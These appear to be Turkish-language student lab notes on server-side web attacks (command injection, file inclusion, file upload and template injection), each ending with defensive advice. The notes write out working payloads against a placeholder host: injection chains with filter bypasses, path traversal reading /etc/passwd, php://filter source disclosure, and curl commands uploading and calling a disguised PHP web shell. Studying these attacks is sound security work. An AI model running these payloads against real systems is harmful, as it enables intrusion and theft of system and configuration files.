# Hafta 7 — Sunucu Taraflı Web Açıkları

Bu hafta saldırıları sunucunun içine taşıdım: komut çalıştırma, dosya okuma/dahil etme, zararlı dosya yükleme ve şablon enjeksiyonu. Dört eğitimde de ortak hedef **uzaktan kod çalıştırma (RCE)**. Notlar kavramın yanında **kullanılan komutları ve adım adım uygulamayı** da içeriyor. (Gerçek hedef/flag/parola yerine `HEDEF` ve örnek değerler var.)

---

## 1. Command Injection

### Kavram
Uygulama kullanıcı girdisini bir işletim sistemi komutuna doğrulamadan ekliyorsa, saldırgan kendi shell komutunu çalıştırır (hedef: **işletim sistemi**).
- **Result-based:** çıktı sayfada görünür. **Blind:** görünmez; `sleep` ile yanıt süresinden doğrulanır.

### Sömürü — operatörler ve payload'lar
Zincirleme: `;` (sıralı) · `&&` (ilki başarılıysa) · `||` (başarısızsa) · `|` (pipe) · `%0a` (yeni satır).
```bash
# nslookup sonuç-tabanlı bir alanda; geçerli domain + ; + komut
HEDEF alan adı; id
example.com && whoami          # Linux kullanıcı
example.com | systeminfo       # Windows (örnek)
127.0.0.1; sleep 5             # Blind doğrulama (yanıt 5sn gecikirse açık var)
```

### Filtre atlatma — uyguladığım
Boşluk ve kelime engelliyken `cat database.php` çalışmadı; şöyle aştım:
```bash
# boşluk engelli -> ${IFS}; "cat"/"ls" kelimesi engelli -> tırnakla böl
c"a"t${IFS}database.php
ca\t${IFS}database.php
a=c;b=at;$a$b${IFS}database.php
```
`${IFS}` = Internal Field Separator (boşluk yerine geçer). `c"a"t` kabukta `cat` olur ama blacklist'e takılmaz.

### Korunma
Girdi doğrulama (whitelist) · komut çağırmaktan kaçınma · **`escapeshellarg()`** / `escapeshellcmd()`. **Araç:** Commix.

---

## 2. File Inclusion (LFI / RFI)

### Kavram
Uygulama hangi dosyayı dahil edeceğini (`include()`) kullanıcı girdisinden alıyor.
- **LFI:** sunucudaki **yerel** dosyaları dahil (path traversal ile).
- **RFI:** **uzak** (URL) dosyaları dahil; `allow_url_include` açık olmalı (varsayılan kapalı).

### Sömürü — uyguladığım
```bash
# /etc/passwd oku (path traversal)
curl -sk "https://HEDEF/?page=../../../../etc/passwd"

# PHP kaynağını ÇALIŞTIRMADAN oku (config'teki bilgileri görmek için kritik)
curl -sk "https://HEDEF/?page=php://filter/convert.base64-encode/resource=config.php"
# dönen base64'ü çöz:
echo 'PD9waHAg...' | base64 -d
```
**Log Poisoning:** log dosyasına (`/var/log/apache2/access.log`) PHP yazıp LFI ile dahil ederek RCE.

### Bypass'lar
`../` siliniyorsa `....//` · URL kodu `%2e%2e%2f` · çift kod `%252e` · (eski PHP) null byte `%00`.

### Korunma
Whitelist · `basename()` · sabit yol · `allow_url_include`/`allow_url_fopen` kapat.

---

## 3. Unrestricted File Upload

### Kavram
Yükleme işlevi dosya türünü/uzantısını/içeriğini doğrulamıyorsa -> **web shell** yüklenip RCE.
Web shell = `cmd` adlı GET parametresini PHP `system()` fonksiyonuyla işletim sisteminde çalıştıran tek satırlık script. (Buraya canlı payload yazmıyorum; mantık bu.)

### Filtreler ve atlatma — uyguladığım (üçünü aynı anda)
```bash
# 1) Uzantı blacklist (.php engelli) -> .phtml/.php5/.pht/.phar
# 2) Content-Type kontrolü -> başlığı image/png yap
# 3) Magic byte kontrolü -> dosya başına GIF89a ekle
# dosya içeriği: "GIF89a" sihirli baytı + tek satır PHP web shell
printf 'GIF89a\n<?php /* system($_GET[cmd]) */ ?>\n' > shell.phtml
curl -sk -F "input_image=@shell.phtml;type=image/png" "https://HEDEF/upload.php"
# yüklenince komut çalıştırma:
curl -sk "https://HEDEF/uploads/shell.phtml?cmd=id"
```

### Güvenli kod işaretleri
`mime_content_type()` (içeriğe bakar, başlıkla aşılamaz) · `pathinfo()` · whitelist (tür+uzantı) · `basename()`.
**Önemli:** birden çok filtre varsa hepsi aynı anda aşılmalı (uzantı + Content-Type + imza).

---

## 4. Server-Side Template Injection (SSTI)

### Kavram
Kullanıcı girdisi bir **şablon motoruna** doğrudan veriliyorsa motor ifadeyi çalıştırır -> uçta RCE.

### Tespit
```
{{7*7}}      -> 49 dönerse SSTI var
{{7*'7'}}    -> Jinja2: 7777777 | Twig: 49   (motor ayrımı)
```
**Motorlar:** Jinja2/Mako -> Python · Twig/Smarty -> PHP · Freemarker/Velocity -> Java · Razor -> .NET.

### Sömürü
Motorun iç nesnelerine erişip (ör. Python'da `__globals__` zinciri) OS komutlarına/dosya okumaya ulaşma. **Araç:** Tplmap / SSTImap.

### Korunma
Girdiyi şablon değil **veri** olarak ver · sandbox · logic-less şablon.

---

## Önemli Çıkarımlar
- Dört açığın kök sebebi aynı: **güvenilmeyen girdinin** komuta, dosya yoluna, dosya sistemine veya şablona doğrulanmadan karışması.
- **Filtre ≠ güvenlik:** blacklist'ler aşılır (`${IFS}`, `c"a"t`, uzantı/imza/başlık oyunları). Doğru çözüm **whitelist + veriyi koddan ayırmak**.
- `php://filter` ile PHP kaynağını çalıştırmadan okumak çok güçlü keşif tekniği.
- Çıktının nasıl göründüğünü anlamak önemli: result-based mi, blind mi (`sleep`/`SLEEP`).

> *Not: Sınav cevapları, parolalar ve flag'ler gizlilik için burada paylaşılmaz — yalnızca kavramlar, komutlar ve yöntemler anlatılır.*

## Durum
Hafta 7 tamamlandı — Command Injection, File Inclusion (LFI/RFI), Unrestricted File Upload, SSTI.
